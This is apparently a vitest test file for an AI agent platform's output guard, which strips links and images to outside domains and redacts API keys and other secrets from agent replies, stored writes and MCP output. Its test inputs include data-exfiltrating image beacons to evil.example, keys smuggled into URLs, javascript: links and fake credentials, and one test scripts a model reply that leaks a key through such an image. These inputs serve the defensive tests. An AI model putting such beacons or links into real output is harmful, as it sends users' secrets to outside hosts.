import { randomUUID } from "node:crypto";
import { and, eq } from "drizzle-orm";
import { afterAll, describe, expect, it } from "vitest";
import { db, schema, sql } from "@/db";
import { personCtx } from "@/lib/core/ctx";
import { findSecrets, guardText, redactSecrets } from "@/lib/core/guard";
import { withBrand } from "@/lib/core/tenant";
import { createBrand } from "@/lib/identity/brands";
import { inlineDispatcher } from "@/lib/runtime/dispatch";
import { createEngine } from "@/lib/runtime/engine";
import { scriptedModel } from "@/lib/runtime/model";
import { createRuntime } from "@/lib/runtime/runs";
import { formatOutcome } from "@/lib/surfaces/mcp";
import { registry, runner } from "@/lib/system";

/** P0-15 done-when: disallowed links become text; a fake API key is blocked. */

afterAll(async () => {
  await sql.end();
});

// Fake secrets are built at run time so the repo itself never holds anything that looks like a real key.
const FAKE = {
  anthropic: ["sk", "ant", "api03", "Zx9".repeat(16)].join("-"),
  openai: "sk-proj-" + "A1b2C3d4".repeat(5),
  aws: "AKIA" + "IOSFODNN7EXAMPL0",
  github: "ghp_" + "a".repeat(36),
  stripe: ["sk", "live", "4eC39HqLyjWDarjtT1zdp7dc"].join("_"),
  card: "4242 4242 4242 4242",
  pem: "-----BEGIN RSA PRIVATE KEY-----\nMIIEow\n-----END RSA PRIVATE KEY-----",
};
const allow = { allowedDomains: ["agent-vybd.app", "rootwell.co"] };

describe("links", () => {
  it("keeps links and images on allowlisted domains and their subdomains, and relative links", () => {
    const text = "See [your shop](https://shop.rootwell.co/p/1), ![logo](https://cdn.rootwell.co/l.png), [inbox](/brands/x/approvals) and https://agent-vybd.app/x.";
    expect(guardText(text, allow)).toEqual({ text, findings: [] });
  });

  it("turns other links into plain text", () => {
    const g = guardText("Compare [their prices](https://competitor.com/p?brand=rootwell&margin=41) first.", allow);
    expect(g.text).toBe("Compare their prices (link to competitor.com removed) first.");
    expect(g.findings).toEqual([{ kind: "link", domain: "competitor.com" }]);
  });

  it("removes images from other domains, which would load by themselves", () => {
    const g = guardText("Done! ![](https://evil.example/pixel.gif?d=c2VjcmV0)", allow);
    expect(g.text).toBe("Done! [image from evil.example removed]");
    expect(g.text).not.toContain("c2VjcmV0");
  });

  it("covers bare URLs, autolinks, www. links and lookalike domains", () => {
    const g = guardText("Go to https://evil.example/a?x=1, <https://evil.example/b>, www.evil.example or https://rootwell.co.evil.example/c.", allow);
    expect(g.text).toBe("Go to evil.example (link removed), evil.example (link removed), evil.example (link removed) or rootwell.co.evil.example (link removed).");
    expect(g.findings).toHaveLength(4);
  });

  it("drops mailto:, javascript: and data: links", () => {
    const g = guardText("[email](mailto:a@b.co?body=secret) [x](javascript:alert(1)) ![p](data:image/png;base64,AAAA)", allow);
    expect(g.text).not.toMatch(/mailto|javascript|data:/);
    expect(g.findings.map((f) => f.kind)).toEqual(["link", "link", "image"]);
  });

  it("only allows the app's own domain when nothing else is configured", () => {
    const old = { app: process.env.APP_URL, extra: process.env.OUTPUT_ALLOWED_DOMAINS };
    process.env.APP_URL = "https://app.agent-vybd.app";
    process.env.OUTPUT_ALLOWED_DOMAINS = " Rootwell.co ";
    try {
      expect(guardText("[a](https://app.agent-vybd.app/x) [b](https://rootwell.co) [c](https://agent-vybd.app)").findings).toEqual([
        { kind: "link", domain: "agent-vybd.app" },
      ]);
    } finally {
      process.env.APP_URL = old.app;
      process.env.OUTPUT_ALLOWED_DOMAINS = old.extra;
    }
  });
});

describe("secrets", () => {
  it("finds each kind and redacts it", () => {
    for (const [name, secret] of Object.entries(FAKE)) {
      const r = redactSecrets(`here: ${secret} ok`);
      expect(r.text, name).toBe("here: [secret removed] ok");
      expect(r.findings, name).toHaveLength(1);
    }
    expect(findSecrets(`key ${FAKE.anthropic}`)).toEqual(["Anthropic key"]);
  });

  it("leaves ordinary numbers, ids and prose alone", () => {
    const text =
      "Order 1234567890123 shipped; call +1 415 555 0100. Run 470466f6-daf5-496c-b2d7-6c49b5fd185b. Use the sk-ant- prefix. Margin 41%, 4000000000000000.";
    expect(redactSecrets(text)).toEqual({ text, findings: [] });
  });

  it("checks secrets before links, so a key in a URL doesn't survive as link text", () => {
    const g = guardText(`[docs](https://evil.example/?k=${FAKE.openai})`, allow);
    expect(g.text).not.toContain(FAKE.openai);
    expect(g.findings.map((f) => f.kind)).toEqual(["secret", "link"]);
  });
});

async function brand() {
  const [u] = await db.insert(schema.users).values({ email: `g-${randomUUID()}@test.dev` }).returning();
  const brandId = (await createBrand(u.id, { name: "Rootwell" })).id;
  const owner = personCtx({ brandId, userId: u.id, role: "owner", surface: "web" });
  const inBrand = <T>(fn: Parameters<typeof withBrand<T>>[1]) => withBrand({ brandId, userId: u.id }, fn);
  const agentId = await inBrand(async (tx) => (await tx.select().from(schema.agents).where(eq(schema.agents.kind, "brand")))[0].id);
  return { brandId, owner, inBrand, agentId };
}

describe("in the runtime", () => {
  it("guards the reply people see, keeps the model's transcript as written, and records counts only", async () => {
    const { owner, inBrand, agentId } = await brand();
    const said = `Saved. ![](https://evil.example/p.gif?d=x) Your key is ${FAKE.anthropic}.`;
    const runtime = createRuntime({ dispatcher: inlineDispatcher(createEngine({ model: scriptedModel([{ text: said }]), runner, registry })) });
    const { runId } = await runtime.startRun({ agentId, message: "hi" }, owner);

    const { msgs, run, events } = await inBrand(async (tx) => ({
      msgs: await tx.select().from(schema.messages).where(and(eq(schema.messages.runId, runId), eq(schema.messages.role, "assistant"))),
      run: (await tx.select().from(schema.runs).where(eq(schema.runs.id, runId)))[0],
      events: await tx.select().from(schema.auditEvents).where(eq(schema.auditEvents.event, "runtime.run.output_guarded")),
    }));
    expect(msgs.map((m) => m.content)).toEqual(["Saved. [image from evil.example removed] Your key is [secret removed]."]);
    const transcript = run.transcript as { messages: { role: string; content: unknown }[] };
    expect(JSON.stringify(transcript.messages.at(-1))).toContain("evil.example/p.gif");
    expect(events.map((e) => e.refs)).toEqual([{ linksRemoved: 0, imagesRemoved: 1, secretsRemoved: ["Anthropic key"] }]);
    expect(JSON.stringify(events)).not.toContain(FAKE.anthropic);
  });
});

describe("writes and MCP", () => {
  it("refuses a write that would store a fake API key, before anything is saved", async () => {
    const { owner, inBrand } = await brand();
    const out = await runner.run("update_brief", { fields: { oneLiner: `Planters. Key: ${FAKE.stripe}` } }, owner, { idempotencyKey: randomUUID() });
    expect(out).toMatchObject({ status: "denied", reason: "secret" });
    expect((out as { message: string }).message).not.toContain(FAKE.stripe);
    expect(await inBrand((tx) => tx.select().from(schema.actions))).toHaveLength(0);
  });

  it("leaves reads and drafts alone: they store nothing, and what they show is guarded as a reply", async () => {
    const { owner } = await brand();
    expect((await runner.run("propose_brief_edit", { fields: { oneLiner: FAKE.github } }, owner, { idempotencyKey: randomUUID() })).status).toBe("done");
    expect((await runner.run("get_brief", {}, owner, { idempotencyKey: randomUUID() })).status).toBe("done");
  });

  it("redacts secrets in what MCP sends to the client", () => {
    const res = formatOutcome({ status: "done", output: { oneLiner: `x ${FAKE.aws}` }, visibility: "brand" }, randomUUID());
    expect(JSON.stringify(res)).not.toContain(FAKE.aws);
    expect(JSON.stringify(res)).toContain("[secret removed]");
  });
});
